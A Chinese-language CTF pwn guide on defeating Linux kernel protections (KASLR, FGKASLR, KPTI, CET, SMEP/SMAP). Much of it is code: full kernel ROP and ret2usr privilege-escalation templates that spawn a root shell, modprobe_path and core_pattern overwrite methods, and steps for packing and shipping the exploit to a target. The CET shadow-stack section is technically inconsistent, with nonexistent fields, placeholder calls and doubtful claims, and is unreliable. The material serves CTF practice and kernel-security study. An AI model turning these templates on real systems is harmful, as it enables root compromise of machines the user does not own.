# CTF Pwn - 内核保护绕过

## 目录
- [KASLR 与 FGKASLR 绕过](#kaslr-and-fgkaslr-bypass)
  - [通过栈泄漏绕过 KASLR（hxp CTF 2020）](#kaslr-bypass-via-stack-leak-hxp-ctf-2020)
  - [FGKASLR 绕过（hxp CTF 2020）](#fgkaslr-bypass-hxp-ctf-2020)
- [KPTI 绕过方法](#kpti-bypass-methods)
  - [方法 1：swapgs_restore 跳板](#method-1-swapgs_restore-trampoline)
  - [方法 2：信号处理器（SIGSEGV）](#method-2-signal-handler-sigsegv)
  - [方法 3：通过 ROP 修改 modprobe_path](#method-3-modprobe_path-via-rop)
  - [方法 4：通过 ROP 修改 core_pattern](#method-4-core_pattern-via-rop)
- [CET 影子栈（SHSTK）与 IBT — 信号帧绕过（Wolv / IERAE 2024）](#cet-shadow-stack-shstk-and-ibt--signal-frame-bypass-wolv--ierae-2024)
- [SMEP / SMAP 绕过](#smep--smap-bypass)
- [KPTI / SMEP / SMAP 速查表](#kpti--smep--smap-quick-reference)
- [GDB 内核模块调试](#gdb-kernel-module-debugging)
- [Initramfs 与 virtio-9p 工作流](#initramfs-and-virtio-9p-workflow)
- [在未启用 CONFIG_KALLSYMS_ALL 时查找符号偏移](#finding-symbol-offsets-without-config_kallsyms_all)
- [利用模板](#exploit-templates)
  - [完整内核 ROP 模板（SMEP + KPTI）](#full-kernel-rop-template-smep--kpti)
  - [ret2usr 模板（无 SMEP/SMAP）](#ret2usr-template-no-smepsmap)
- [利用投递](#exploit-delivery)

---

## KASLR 与 FGKASLR 绕过

### 通过栈泄漏绕过 KASLR（hxp CTF 2020）

从栈中泄漏一个内核 text 指针，以计算 KASLR（Kernel Address Space Layout Randomization，内核地址空间布局随机化）偏移：

```c
// Kernel base without KASLR
#define KERNEL_BASE 0xffffffff81000000

unsigned long leak[40];
read(fd, leak, sizeof(leak));  // oversized read from vulnerable module

// leak[38] contains a randomized kernel text pointer
unsigned long kaslr_offset = (leak[38] & 0xffffffffffff0000) - KERNEL_BASE;

// Apply offset to all addresses
unsigned long commit_creds_kaslr = commit_creds + kaslr_offset;
unsigned long pop_rdi_ret_kaslr = pop_rdi_ret + kaslr_offset;
```

**其他 KASLR 泄漏来源：**
- `/proc/kallsyms`（如果 `kptr_restrict != 1`）
- `dmesg`（如果 `dmesg_restrict != 1`）
- 内核 oops 消息（如果 oops 不会 panic）
- 通过 UAF 读取包含 text 指针的已释放内核对象
- `modprobe_path` 只有 1 字节熵——可用 AAW 暴力枚举

### FGKASLR 绕过（hxp CTF 2020）

FGKASLR（Function Granular KASLR，函数粒度 KASLR）会随机化单个函数，但 `.text` 段前部（大约到偏移 `0x400dc6` 为止）相对于内核基址仍保持固定偏移。来自该范围的 gadget 可安全使用。

**方法 1：只使用未受影响的 `.text` gadget**

```bash
# Find gadgets only in the non-randomized range
ropr --no-uniq -R "^pop rdi; ret;|^swapgs" ./vmlinux | \
    awk -F: '{if (strtonum("0x"$1) < 0xffffffff81400dc6) print}'
```

`swapgs_restore_regs_and_return_to_usermode` 位于未受影响的 `.text` 段，只需 KASLR 基址偏移即可使用。

**方法 2：通过 `__ksymtab` 解析被随机化的函数**

`__ksymtab` 表项使用相对偏移而非绝对地址。`__ksymtab` 段本身不受 FG-KASLR 随机化：

```c
// struct kernel_symbol { int value_offset; int name_offset; int namespace_offset; };
// Real address = &ksymtab_entry + entry.value_offset

unsigned long ksymtab_prepare_kernel_cred = 0xffffffff81f8d4fc; // from /proc/kallsyms
unsigned long ksymtab_commit_creds = 0xffffffff81f87d90;

// ROP chain to read ksymtab entry and compute real address:
// 1. Load ksymtab address into rax
payload[off++] = pop_rax_ret + kaslr_offset;
payload[off++] = ksymtab_prepare_kernel_cred + kaslr_offset;
// 2. Read 4-byte relative offset: mov eax, [rax]
payload[off++] = mov_eax_deref_rax_pop1_ret + kaslr_offset;
payload[off++] = 0x0;
// 3. Return to userland to compute: real_addr = ksymtab_addr + kaslr_offset + offset
payload[off++] = kpti_trampoline + kaslr_offset + 22;
payload[off++] = 0; payload[off++] = 0;
payload[off++] = (unsigned long)resolve_and_continue;
// ...

void resolve_and_continue() {
    // eax contains the relative offset read from ksymtab
    unsigned long resolved = ksymtab_prepare_kernel_cred + kaslr_offset + fetched_offset;
    // Now use resolved address in next ROP stage
}
```

**关键要点：** FG-KASLR 需要多阶段利用：先返回用户态，根据 `__ksymtab` 偏移计算出真实地址，然后使用解析出的函数地址通过第二个 ROP 链重新进入内核。

---

## KPTI 绕过方法

KPTI（Kernel Page Table Isolation，内核页表隔离）将内核页表与用户页表分开。简单的 `swapgs; iretq` 会失败，因为用户页表没有被恢复。四种绕过方法：

### 方法 1：swapgs_restore 跳板

内核函数 `swapgs_restore_regs_and_return_to_usermode` 处理完整的 KPTI 返回序列。跳转到偏移 +22 处可跳过寄存器恢复的前导代码，直接落到 CR3 切换 + `swapgs` + `iretq` 序列：

```c
// Symbol from /proc/kallsyms or vmlinux
unsigned long kpti_trampoline = 0xffffffff81200f10;

// In ROP chain, after commit_creds:
payload[off++] = kpti_trampoline + 22;  // skip to mov rdi,rsp; ... swapgs; iretq
payload[off++] = 0x0;                    // padding (popped by trampoline)
payload[off++] = 0x0;                    // padding
payload[off++] = user_rip;
payload[off++] = user_cs;
payload[off++] = user_rflags;
payload[off++] = user_sp;
payload[off++] = user_ss;
```

**关键要点：** +22 偏移跳过该函数的寄存器弹出/恢复序列，直接进入切换 CR3、执行 `swapgs` 和 `iretq` 的位置。该偏移在不同内核版本间可能不同——请通过反汇编该函数进行确认。

### 方法 2：信号处理器（SIGSEGV）

在利用前注册一个 SIGSEGV 处理器。当 `iretq` 未经 KPTI 处理直接返回时，缺页异常会触发 SIGSEGV，处理器捕获该信号后启动 shell：

```c
#include <signal.h>

void spawn_shell() {
    if (getuid() == 0) system("/bin/sh");
}

// Before exploit:
struct sigaction sa;
sa.sa_handler = spawn_shell;
sigemptyset(&sa.sa_mask);
sa.sa_flags = 0;
sigaction(SIGSEGV, &sa, NULL);
```

ROP 链仍然调用 `commit_creds(prepare_kernel_cred(0))` 并执行 `swapgs; iretq` 返回用户态。尽管由于页表错误导致返回时发生缺页异常，凭据此时已经提交完成。SIGSEGV 处理器将以 root 权限运行。

### 方法 3：通过 ROP 修改 modprobe_path

无需返回用户态，而是直接覆写 `modprobe_path`：在内核 ROP 链中使用 `pop rax; pop rdi; mov [rdi], rax; ret` gadget 完成。不需要任何 KPTI 处理——写入完全在内核上下文中完成。

完整技术、触发序列和 ROP payload 见 [kernel.md - modprobe_path Overwrite](kernel.md#modprobe_path-overwrite)。

### 方法 4：通过 ROP 修改 core_pattern

与方法 3 类似，但将 `core_pattern` 覆写为管道命令（例如 `"|/evil"`）。当任意进程崩溃时，内核会以 root 身份执行该管道程序。

完整技术及如何查找 `core_pattern` 地址见 [kernel.md - core_pattern Overwrite](kernel.md#core_pattern-overwrite)。

---

## CET 影子栈（SHSTK）与 IBT — 信号帧绕过（Wolv / IERAE 2024）

**保护机制：**
- **SHSTK（Shadow Stack）：** 位于 `SSP`（shadow stack pointer，影子栈指针）的硬件影子栈——每次 `CALL` 都会将返回地址同时压入普通栈和影子栈；`RET` 会检查两者是否一致。内核通过 `WRSS`/`WRUSS` 和 `MSR_IA32_PL0_SSP` 强制执行。
- **IBT（Indirect Branch Tracking）：** 间接调用/跳转必须落在 `ENDBR64` 上。

**为什么信号帧能绕过 SHSTK：** 在 `sigreturn` / `sigaltstack` 时，内核会从信号帧的 `xsave` 区域（`struct sigcontext` + `xsaves`）*恢复*用户线程的影子栈指针。该帧由用户态控制，因此攻击者可以把 `SSP` 设置为攻击者控制的影子栈，并在其中放入 ROP 返回地址。

**Wolv / IERAE 2024 模式（用于启用 CET 的 Pwn2Own / CTF 内核题）：**

```c
// 1. Prepare alt signal stack that is also a valid shadow stack
void *shstk_mem = mmap(NULL, 0x2000, PROT_READ|PROT_WRITE,
                       MAP_PRIVATE|MAP_ANONYMOUS|MAP_STACK, -1, 0);
unsigned long ssp = (unsigned long)shstk_mem + 0x2000 - 8;

 // 2. Mark it as shadow stack (requires CET arch_prctl)
arch_prctl(ARCH_SHSTK_ENABLE, ...); // ARCH_SHSTK_ENABLE = 0x5001; or kernel auto-marks sigaltstack
arch_prctl(ARCH_CET_ALLOC_SHSTK, &ssp);

// 3. Push attacker ROP addresses onto shadow stack (must mirror normal stack)
*(unsigned long *)ssp = (unsigned long)pop_rdi_ret;
*(unsigned long *)(ssp - 8) = 0;
*(unsigned long *)(ssp - 16) = (unsigned long)prepare_kernel_cred;

// 4. Raise signal with controlled sigframe that restores SSP to ssp
struct sigaction sa = { .sa_sigaction = handler, .sa_flags = SA_SIGINFO | SA_ONSTACK };
sigaltstack(&(stack_t){ .ss_sp = shstk_mem, .ss_size = 0x2000, .ss_flags = 0 }, NULL);
sigaction(SIGUSR1, &sa, NULL);

// handler builds fake sigcontext at its stack:
void handler(int sig, siginfo_t *info, void *ucontext) {
    ucontext_t *uc = (ucontext_t *)ucontext;
    // Overwrite SSP in the saved xsave area that sigreturn will restore
    // On x86-64 cet, SSP is at uc->uc_mcontext.__ssp (or xsaves offset 0x1f8)
    uc->uc_mcontext.__ssp = ssp - 16; // point to our fake shadow stack
    // Also set normal RSP/RIP for the rop chain
    uc->uc_mcontext.gregs[REG_RSP] = (unsigned long)rop_chain;
    uc->uc_mcontext.gregs[REG_RIP] = (unsigned long)pop_rdi_ret;
}

// 5. Trigger sigreturn — kernel does WRSS to restore SSP from uc->uc_mcontext.__ssp
raise(SIGUSR1);
// → sigreturn restores both normal stack and shadow stack to attacker values
// → RET now succeeds because shadow stack matches normal stack
```

**更简单的变体——直接使用 `sigreturn` ROP，无需 `arch_prctl`：**
```python
from pwn import *

# If the exploit already has an arbitrary write to set up a fake signal frame on stack:
frame = SigreturnFrame()
frame.rax = constants.SYS_execve
frame.rdi = binsh_addr
frame.rsi = 0
frame.rdx = 0
frame.rip = syscall_ret
frame.rsp = normal_rop_addr
# NOTE: pwntools SigreturnFrame has no ssp field. For CET shadow-stack control,
# build the raw frame then patch the SSP slot in the xsave area manually, and
# push a matching shadow-stack ROP pivot so RET pairs with the restored SSP:
raw = bytearray(bytes(frame))
# SSP lives in the signal frame's shadow-stack area (bytes 0x1e8-0x200 on
# CET-aware kernels); overwrite it so the kernel restores a valid SSP on sigreturn
ssp_offset = 0x1e8
raw[ssp_offset:ssp_offset + 8] = p64(fake_shstk_addr)
# Mirror the normal-stack ROP chain onto the fake shadow stack so each RET
# finds the same return address on both stacks
fake_shstk = flat([pop_rdi_ret, 0, prepare_kernel_cred])
```

**关键要点：**
- 如果攻击者能触发信号，CET 影子栈就*不是*障碍——`sigreturn` 是一个特权级的 `WRSS` gadget，可从用户态控制的内存恢复 `SSP`。
- IBT 也一并被绕过：信号处理器返回使用 `IRET` 而非间接 `JMP`，因此不检查 `ENDBR64`。一旦 `SSP` 受控，标准 kROP 即可工作。
- 在没有 `ARCH_CET_ALLOC_SHSTK` 的内核上，攻击者可以复用现有的影子栈映射，先通过已有的写原语覆写其内容，然后借助信号帧切换 `SSP`，具体通过 `SHSTK` 偏移实现。
- 检测：检查 `cat /proc/cpuinfo | grep cet`，以及 `rdmsr 0x6a2`（IA32_PL0_SSP）或 `arch_prctl(ARCH_CET_STATUS)`——如果 CET 已启用，任何 RIP 劫持都必须同时控制影子栈。

**参考：** Wolv / IERAE — *Bypassing Intel CET with Signal Frames*（2024），Black Hat Asia 2024；内核补丁 `x86/cet: handle signal shadow stack`。

## SMEP / SMAP 绕过

**SMEP（Supervisor Mode Execution Prevention）：** 阻止内核态执行用户态页面。
- **绕过：** 使用内核 ROP（kROP）链——所有 gadget 均来自内核 `.text`。见 [kernel.md - Kernel ROP](kernel.md#kernel-rop-with-prepare_kernel_cred--commit_creds)。

**SMAP（Supervisor Mode Access Prevention）：** 阻止内核态访问用户态内存。
- **绕过：** 使用驻留在堆上的链（全部数据位于内核堆）的 kROP，或使用 `stac`/`clac` gadget 临时禁用 SMAP。

**直接修改 CR4（旧内核）：** 写 CR4 以清除 SMEP/SMAP 位。在现代内核上被 `native_write_cr4()` 的固定机制阻止。

---

## KPTI / SMEP / SMAP 速查表

| 保护机制 | 阻止的行为 | 绕过方法 |
|-----------|--------|--------|
| SMEP | 内核执行用户态页面 | kROP（内核 ROP 链）——见 [kernel.md](kernel.md#kernel-rop-with-prepare_kernel_cred--commit_creds) |
| SMAP | 内核访问用户态内存 | 使用驻留堆上的链的 kROP、`stac`/`clac` gadget |
| 无 SMEP/SMAP | （无） | [ret2usr](kernel.md#ret2usr-no-smepsmap) — 直接调用用户态提权函数 |
| KPTI | 内核页表隔离 | [跳板](#method-1-swapgs_restore-trampoline)、[信号处理器](#method-2-signal-handler-sigsegv)、[modprobe_path](#method-3-modprobe_path-via-rop)、[core_pattern](#method-4-core_pattern-via-rop) |

带代码的详细绕过技术见 [KPTI 绕过方法](#kpti-bypass-methods)。

---

## GDB 内核模块调试

在 GDB 中加载存在漏洞的内核模块符号，以进行源码级调试：

```bash
# 1. Find module load address (as root inside QEMU)
cat /proc/modules
# vuln 16384 0 - Live 0xffffffffc0000000 (O)

# 2. In GDB, load module symbols at that address
(gdb) target remote localhost:1234
(gdb) add-symbol-file vuln.ko 0xffffffffc0000000
(gdb) b swrite            # breakpoint on module function
(gdb) c

# 3. Inspect stack after breakpoint hit
(gdb) x/20xg $rsp-0x90    # examine stack buffer
(gdb) search "AAAAAAAA"   # find buffer location (pwndbg)
```

**注意：** `/proc/modules` 需要 root 权限才能读取实际地址。非 root 用户看到的是被清零的地址。可修改 `/init` 以在调试时保留 root。

---

## Initramfs 与 virtio-9p 工作流

**通过 virtio-9p 共享目录**——在宿主机与 QEMU 之间传输 exploit，无需重新构建 initramfs：
```bash
# Add to QEMU launch script:
-fsdev local,security_model=passthrough,id=fsdev0,path=./share \
-device virtio-9p-pci,id=fs0,fsdev=fsdev0,mount_tag=hostshare

# Inside QEMU guest (add to /init or run manually):
mkdir -p /home/ctf && mount -t 9p -o trans=virtio,version=9p2000.L hostshare /home/ctf

# On host, compile exploit into shared directory:
gcc exploit.c -static -o ./share/exploit
```

**解包并修改 initramfs：**
```bash
# Extract
mkdir initramfs && cd initramfs
gzip -dc ../initramfs.cpio.gz | cpio -idmv

# Modify /init for debugging (get root shell instead of unprivileged user)
# Comment out: exec su -l ctf
# Add: /bin/sh

# Rebuild
find . -print0 | cpio --null -ov --format=newc | gzip -9 > ../initramfs.cpio.gz
```

**为调试对 `/init` 的关键修改：**
- 注释掉 `exec su -l ctf`（或类似内容）以保留 root 权限
- 注释掉 `echo 1 > /proc/sys/kernel/kptr_restrict` 以查看 `/proc/kallsyms`
- 注释掉 `echo 1 > /proc/sys/kernel/dmesg_restrict` 以查看 dmesg
- 注释掉 `chmod 400 /proc/kallsyms` 以读取符号地址

---

## 在未启用 CONFIG_KALLSYMS_ALL 时查找符号偏移

默认情况下 `/proc/kallsyms` 只显示 `.text` 符号。诸如 `modprobe_path` 和 `core_pattern` 之类的数据符号需要 `CONFIG_KALLSYMS_ALL=y`。

**查找 modprobe_path：**

```bash
# 1. Get call_usermodehelper_setup address (always in /proc/kallsyms)
cat /proc/kallsyms | grep call_usermodehelper_setup

# 2. In GDB, set breakpoint and trigger
hb *0xffffffff810c8c80
# Trigger: echo -ne '\xff\xff\xff\xff' > /tmp/x && chmod +x /tmp/x && /tmp/x

# 3. Check first argument (RDI = modprobe_path)
(gdb) p/x $rdi
# 0xffffffff8265ff00
(gdb) x/s $rdi
# "/sbin/modprobe"
```

**查找 core_pattern：**

```bash
# 1. Set breakpoint on override_creds (called by do_coredump)
# 2. Crash a process: gcc -static -o crash -xc - <<< 'int main(){((void(*)())0)();}'
# 3. After override_creds returns, disassemble — look for data address in movzx
```

---

## 利用模板

### 完整内核 ROP 模板（SMEP + KPTI）

启用 SMEP 与 KPTI 时的内核栈溢出完整 exploit：

```c
#include <stdio.h>
#include <stdlib.h>
#include <fcntl.h>
#include <unistd.h>
#include <string.h>

// Addresses from vmlinux (apply KASLR offset if needed)
unsigned long prepare_kernel_cred;
unsigned long commit_creds;
unsigned long pop_rdi_ret;
unsigned long mov_rdi_rax_pop1_ret;
unsigned long kpti_trampoline;

// Userland state
unsigned long user_cs, user_ss, user_sp, user_rflags, user_rip;

void save_userland_state() {
    __asm__(".intel_syntax noprefix;"
        "mov %[cs], cs;"
        "mov %[ss], ss;"
        "mov %[sp], rsp;"
        "pushf; pop %[rflags];"
        ".att_syntax;"
        : [cs] "=r"(user_cs), [ss] "=r"(user_ss),
          [sp] "=r"(user_sp), [rflags] "=r"(user_rflags));
    user_rip = (unsigned long)spawn_shell;
}

void spawn_shell() {
    if (getuid() == 0) {
        printf("[+] root!\n");
        system("/bin/sh");
    } else {
        printf("[-] privesc failed\n");
        exit(1);
    }
}

int main() {
    save_userland_state();
    int fd = open("/dev/hackme", O_RDWR);

    // Step 1: Leak canary + KASLR base
    unsigned long leak[40];
    read(fd, leak, sizeof(leak));
    unsigned long cookie = leak[16];
    unsigned long kaslr_offset = (leak[38] & 0xffffffffffff0000) - 0xffffffff81000000;

    // Step 2: Apply KASLR offset
    prepare_kernel_cred += kaslr_offset;
    commit_creds += kaslr_offset;
    pop_rdi_ret += kaslr_offset;
    mov_rdi_rax_pop1_ret += kaslr_offset;
    kpti_trampoline += kaslr_offset;

    // Step 3: Build ROP chain
    unsigned long payload[50];
    int off = 16;
    payload[off++] = cookie;
    payload[off++] = 0;  // rbx
    payload[off++] = 0;  // r12
    payload[off++] = 0;  // rbp

    // prepare_kernel_cred(0) → commit_creds(result)
    payload[off++] = pop_rdi_ret;
    payload[off++] = 0;
    payload[off++] = prepare_kernel_cred;
    payload[off++] = mov_rdi_rax_pop1_ret;
    payload[off++] = 0;  // pop rbx padding
    payload[off++] = commit_creds;

    // KPTI-safe return to userland
    payload[off++] = kpti_trampoline + 22;
    payload[off++] = 0;  // padding
    payload[off++] = 0;  // padding
    payload[off++] = user_rip;
    payload[off++] = user_cs;
    payload[off++] = user_rflags;
    payload[off++] = user_sp;
    payload[off++] = user_ss;

    write(fd, payload, sizeof(payload));
    return 0;
}
```

### ret2usr 模板（无 SMEP/SMAP）

```c
void privesc() {
    __asm__(".intel_syntax noprefix;"
        "movabs rax, %[prepare_kernel_cred];"
        "xor rdi, rdi;"
        "call rax;"
        "mov rdi, rax;"
        "movabs rax, %[commit_creds];"
        "call rax;"
        "swapgs;"
        "mov r15, %[user_ss];   push r15;"
        "mov r15, %[user_sp];   push r15;"
        "mov r15, %[user_rflags]; push r15;"
        "mov r15, %[user_cs];   push r15;"
        "mov r15, %[user_rip];  push r15;"
        "iretq;"
        ".att_syntax;"
        : : [prepare_kernel_cred] "r"(prepare_kernel_cred),
            [commit_creds] "r"(commit_creds),
            [user_ss] "r"(user_ss), [user_sp] "r"(user_sp),
            [user_rflags] "r"(user_rflags),
            [user_cs] "r"(user_cs), [user_rip] "r"(user_rip));
}
```

---

## 利用投递

内核 exploit 通常是较大的静态二进制文件。为远程投递尽量减小体积：

```bash
# 1. Compile with musl-libc (much smaller than glibc)
musl-gcc -static -O2 -o exploit exploit.c

# 2. Strip symbols
strip exploit

# 3. Compress and encode for transfer
gzip exploit && base64 exploit.gz > exploit.b64

# 4. On target: decode and decompress
base64 -d exploit.b64 | gunzip > /tmp/exploit && chmod +x /tmp/exploit

# Optional: UPX compression (further reduces size)
upx --best exploit
```

**常见陷阱：** 如果 exploit 使用 `setxattr()` 并传入文件路径，请确保该文件在远程环境中存在。本地路径（`/tmp/exploit`）可能与远程路径（`/home/user/exploit`）不同。
